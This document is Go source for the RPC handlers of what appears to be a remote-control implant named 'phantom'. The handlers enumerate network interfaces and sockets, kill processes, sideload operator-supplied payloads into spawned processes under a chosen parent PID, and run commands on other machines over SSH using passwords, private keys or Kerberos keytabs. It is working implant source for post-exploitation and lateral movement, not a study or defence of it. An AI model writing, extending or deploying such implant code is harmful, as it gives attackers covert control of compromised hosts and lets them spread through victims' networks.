//go:build linux || darwin || windows

package handlers


import (
	"net"

	"log"

	"github.com/cryptdefender3232/phantom/implant/phantom/netstat"
	"github.com/cryptdefender3232/phantom/implant/phantom/ps"
	"github.com/cryptdefender3232/phantom/implant/phantom/shell/ssh"
	"github.com/cryptdefender3232/phantom/implant/phantom/taskrunner"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"

	"google.golang.org/protobuf/proto"
)

func terminateHandler(data []byte, resp RPCResponse) {

	terminateReq := &phantompb.TerminateReq{}
	err := proto.Unmarshal(data, terminateReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	var errStr string
	if int(terminateReq.Pid) <= 1 && !terminateReq.Force {
		errStr = "Cowardly refusing to terminate process without force"
	} else {
		err = ps.Kill(int(terminateReq.Pid))
		if err != nil {
			log.Printf("Failed to kill process %s", err)
			errStr = err.Error()
		}
	}

	data, err = proto.Marshal(&phantompb.Terminate{
		Pid: terminateReq.Pid,
		Response: &commonpb.Response{
			Err: errStr,
		},
	})
	resp(data, err)
}

func sideloadHandler(data []byte, resp RPCResponse) {
	sideloadReq := &phantompb.SideloadReq{}
	err := proto.Unmarshal(data, sideloadReq)
	if err != nil {
		return
	}
	result, err := taskrunner.Sideload(sideloadReq.GetProcessName(), sideloadReq.GetProcessArgs(), sideloadReq.GetPPid(), sideloadReq.GetData(), sideloadReq.GetArgs(), sideloadReq.Kill)
	errStr := ""
	if err != nil {
		errStr = err.Error()
	}
	sideloadResp := &phantompb.Sideload{
		Result: result,
		Response: &commonpb.Response{
			Err: errStr,
		},
	}
	data, err = proto.Marshal(sideloadResp)
	resp(data, err)
}

func ifconfigHandler(_ []byte, resp RPCResponse) {
	interfaces := ifconfig()
	log.Printf("network interfaces: %#v", interfaces)
	data, err := proto.Marshal(interfaces)
	resp(data, err)
}

func ifconfig() *phantompb.Ifconfig {
	netInterfaces, err := net.Interfaces()
	if err != nil {
		return nil
	}

	interfaces := &phantompb.Ifconfig{
		NetInterfaces: []*phantompb.NetInterface{},
	}
	for _, iface := range netInterfaces {
		netIface := &phantompb.NetInterface{
			Index: int32(iface.Index),
			Name:  iface.Name,
		}
		if iface.HardwareAddr != nil {
			netIface.MAC = iface.HardwareAddr.String()
		}
		addresses, err := iface.Addrs()
		if err == nil {
			for _, address := range addresses {
				netIface.IPAddresses = append(netIface.IPAddresses, address.String())
			}
		}
		interfaces.NetInterfaces = append(interfaces.NetInterfaces, netIface)
	}
	return interfaces
}

func netstatHandler(data []byte, resp RPCResponse) {
	netstatReq := &phantompb.NetstatReq{}
	err := proto.Unmarshal(data, netstatReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	result := &phantompb.Netstat{}
	entries := make([]*phantompb.SockTabEntry, 0)

	if netstatReq.UDP {
		if netstatReq.IP4 {
			tabs, err := netstat.UDPSocks(netstat.NoopFilter)
			if err != nil {
				log.Printf("netstat failed: %v", err)
				return
			}
			entries = append(entries, buildEntries("udp", tabs)...)
		}
		if netstatReq.IP6 {
			tabs, err := netstat.UDP6Socks(netstat.NoopFilter)
			if err != nil {
				log.Printf("netstat failed: %v", err)
				return
			}
			entries = append(entries, buildEntries("udp6", tabs)...)
		}
	}

	if netstatReq.TCP {
		var fn netstat.AcceptFn
		switch {
		case netstatReq.Listening:
			fn = func(s *netstat.SockTabEntry) bool {
				return s.State == netstat.Listen
			}
		default:
			fn = func(s *netstat.SockTabEntry) bool {
				return s.State != netstat.Listen
			}
		}

		if netstatReq.IP4 {
			tabs, err := netstat.TCPSocks(fn)
			if err != nil {
				log.Printf("netstat failed: %v", err)
				return
			}
			entries = append(entries, buildEntries("tcp", tabs)...)
		}

		if netstatReq.IP6 {
			tabs, err := netstat.TCP6Socks(fn)
			if err != nil {
				log.Printf("netstat failed: %v", err)
				return
			}
			entries = append(entries, buildEntries("tcp6", tabs)...)
		}
		result.Entries = entries
		data, err := proto.Marshal(result)
		resp(data, err)
	}
}

func buildEntries(proto string, s []netstat.SockTabEntry) []*phantompb.SockTabEntry {
	entries := make([]*phantompb.SockTabEntry, 0)
	for _, e := range s {
		var (
			pid  int32
			exec string
		)
		if e.Process != nil {
			pid = int32(e.Process.Pid)
			exec = e.Process.Name
		}
		entries = append(entries, &phantompb.SockTabEntry{
			LocalAddr: &phantompb.SockTabEntry_SockAddr{
				Ip:   e.LocalAddr.IP.String(),
				Port: uint32(e.LocalAddr.Port),
			},
			RemoteAddr: &phantompb.SockTabEntry_SockAddr{
				Ip:   e.RemoteAddr.IP.String(),
				Port: uint32(e.RemoteAddr.Port),
			},
			SkState: e.State.String(),
			UID:     e.UID,
			Process: &commonpb.Process{
				Pid:        pid,
				Executable: exec,
			},
			Protocol: proto,
		})
	}
	return entries

}

func runSSHCommandHandler(data []byte, resp RPCResponse) {
	commandReq := &phantompb.SSHCommandReq{}
	err := proto.Unmarshal(data, commandReq)
	if err != nil {
		log.Printf("error decoding message: %s\n", err.Error())
		return
	}
	stdout, stderr, err := ssh.RunSSHCommand(commandReq.Hostname,
		uint16(commandReq.Port),
		commandReq.Username,
		commandReq.Password,
		commandReq.PrivKey,
		commandReq.Krb5Conf,
		commandReq.Keytab,
		commandReq.Realm,
		commandReq.Command,
	)
	commandResp := &phantompb.SSHCommand{
		Response: &commonpb.Response{},
		StdOut:   stdout,
		StdErr:   stderr,
	}
	if err != nil {
		commandResp.Response.Err = err.Error()
	}
	data, err = proto.Marshal(commandResp)
	resp(data, err)
}
